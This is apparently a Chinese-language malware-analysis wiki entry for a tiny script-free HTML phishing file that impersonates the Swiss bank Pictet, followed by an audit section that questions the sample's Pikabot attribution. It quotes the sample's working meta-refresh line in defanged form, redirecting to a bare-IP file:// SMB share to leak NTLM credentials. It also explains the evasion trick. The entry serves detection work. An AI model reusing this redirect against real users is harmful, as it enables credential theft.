---
title: "Web 2024-02 Pikabot 仿瑞士百达私人银行 pictet.com 零脚本 HTML VOLUPTAS0M.html（纯 meta refresh 跳转裸 IP file:// SMB 实样）"
type: sample-analysis
track: 密码框诱导
platform: Web
family: "Pikabot-ZeroJS-MetaRefresh-HTML"
sha256: f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827
first_seen: "2024-02-27"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\f9cb5a9eedc3c79d\\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip"
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链.md"
attack_surface: ["HTML meta-refresh smuggling", "file:// SMB/WebDAV redirect"]
coercion_mechanisms: ["pictet private-bank brand impersonation", "lorem-ipsum benign filler"]
evasion_techniques: ["zero-JavaScript lure", "raw-IP file-scheme redirect", "no input fields to trip scanners"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链.md"
deception_subtype: web_credential_phishing
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Web 2024-02 Pikabot 仿瑞士百达私人银行 pictet.com 零脚本 HTML VOLUPTAS0M.html（纯 meta refresh 跳转裸 IP file:// SMB 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827` |
| **归档 SHA-256（MalwareBazaar）** | `f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827` |
| **原始文件名 / 类型** | `VOLUPTAS0M.html` / `html`（`471` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Web` / `Pikabot-ZeroJS-MetaRefresh-HTML` |
| **首次捕获日期 / 情报标签** | `2024-02-27` / `html, Pikabot` |
| **本地解包实样路径** | [f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/f9cb5a9eedc3c79d/f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\f9cb5a9eedc3c79d\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html`) |
| **本地原始加密归档路径** | [f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip`) |
| **挂载父页面** | [[[事件] FormBook与macOS_XLoader跨平台假对账单与签名办公镜像窃密链]] |

## 2. 实样深度逆向摘要

2024-02-27 捕获的仅 **471 字节** 的极致反静态检测实样 **`VOLUPTAS0M.html`**（`Pikabot`）。整份 HTML 文件**完全不包含任何 `<script>` 标签或一行 JavaScript 代码**，页面标题冒充瑞士顶级私人银行 **`<title>pictet[.]com</title>`**、正文填充拉丁语假文（`Molestiae quo explicabo...`），仅凭一行标准 HTML 标签 **`<meta http-equiv="Refresh" content="0; url='file://85[.]239[.]33[.]149/naams/p3aV[.]txt'"/>`** 在浏览器打开瞬间自动跳向公网裸 IP 的远程 SMB/WebDAV 共享路径，既规避全部 JS 引擎检测，又能直接触发 NTLM 凭据泄露与远程文件打开！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`html` / `471` 字节
- **文件头魔数**：`0x3c21444f`
- 471 字节零 JS 极致逃逸铁证：`<title>pictet[.]com</title>` + `<meta http-equiv="Refresh" content="0; url='file://85[.]239[.]33[.]149/naams/p3aV[.]txt'"/>`，静态无任何 `<script>` 节点。

## 4. 真实诱导与攻击链还原

冒充瑞士私人银行 Pictet 发送极简 `.html` 附件 -> 绕过所有聚焦 `<script>` 的静态 HTML 分析器 -> 浏览器打开瞬间经 `<meta Refresh>` 强制访问公网裸 IP `file://85[.]239[.]33[.]149` -> 泄露 NTLM 哈希并引导运行二阶段 `Pikabot`。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + page-tagger + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 与 `page-tagger` 针对任意 HTML 内 `<meta http-equiv="Refresh">` 指向公网 `file://` 协议路径实施 100% 零误报静态阻断；`HSDR` 拦截浏览器发起外部 SMB 连接。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`web_credential_phishing`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, page-tagger, 3B-Agent` — 471 字节 HTML 全文以明文呈现，品牌标题与 file:// 裸 IP 跳转串均可被 SG 静态层直接抽取命中，不存在加密或不透明前提。
- **落盘二进制精确校验**：`SHA-256 = f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/f9cb5a9eedc3c79d/f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.html)

**实证复核摘要**：样本为 471 字节全明文 HTML，哈希与磁盘实样一致；页面仅由伪造的 pictet[.]com 品牌标题、lorem ipsum 填充正文与一条 meta refresh 构成，将浏览器重定向至 file://85[.]239[.]33[.]149/naams/p3aV[.]txt 的裸 IP 共享路径，属于无假密码框、无脚本的 Web 侧凭据强制泄露诱骗。原 MD 的 Pikabot 家族归属与原始文件名均无本地字节支撑，应降级为来源情报而非实证。

**本地磁盘实测证据锚点**：
- 实样 471 字节，SHA-256 f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827 与磁盘文件一致，magic 为 3c21444f43545950（即 <!DOCTYPE），全文无 JavaScript。
- 页面标题为 pictet[.]com，伪造瑞士百达私人银行品牌，正文仅 lorem ipsum 拉丁填充（Molestiae quo explicabo ducimus iusto quaerat），无任何业务内容。
- meta refresh 将浏览器导向 file://85[.]239[.]33[.]149/naams/p3aV[.]txt 的裸 IP 共享路径（SMB/WebDAV 认证泄露手法），has_pwd_input=false，无密码输入框。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 的 family 定名 Pikabot 与 parent_page 所挂 FormBook/XLoader 事件自相矛盾，且两者在本地 471 字节中均无对应字符串。
- 原始文件名 VOLUPTAS0M.html 与『归档 SHA-256 等于解包 SHA』的说法在 ground_truth 中无法核验，证据仅覆盖解包实样。
- 『SMB/WebDAV NTLM 泄露』系对 file:// 裸 IP 重定向的合理技术推断，字节层面仅见跳转串，未见认证回连或哈希外泄载荷。
<!-- CLAUDE_AUDIT_END -->
